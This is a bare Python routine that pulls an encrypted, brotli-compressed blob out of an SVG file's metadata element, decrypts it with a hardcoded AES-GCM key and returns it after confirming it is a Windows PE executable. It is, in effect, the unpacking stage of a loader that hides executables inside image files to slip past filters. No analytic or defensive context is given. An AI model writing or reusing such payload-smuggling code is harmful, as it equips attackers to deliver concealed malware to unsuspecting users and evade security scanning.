import re
import struct
import base64
import brotli
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

KEY_HEX = "35a7f15a14d9b3898a24ae8662f648050e60ed14abf9d8e5eb07b4e6c1e677a5"
SLOT_RE = re.compile(r'<metadata\b[^>]*>([\s\S]*?)</metadata>', re.I)


def open_slot(svg_text):
    match = SLOT_RE.search(svg_text)
    blob = base64.b64decode(re.sub(r"\s+", "", match.group(1)))
    body = AESGCM(bytes.fromhex(KEY_HEX)).decrypt(blob[6:18], blob[18:] , None)
    out = brotli.decompress(body)
    if out[:2] != b"MZ":
        raise ValueError("not PE")
    pe = struct.unpack_from("<I", out, 0x3C)[0]
    if out[pe:pe + 4] != b"PE\x00\x00":
        raise ValueError("bad PE")
    return out
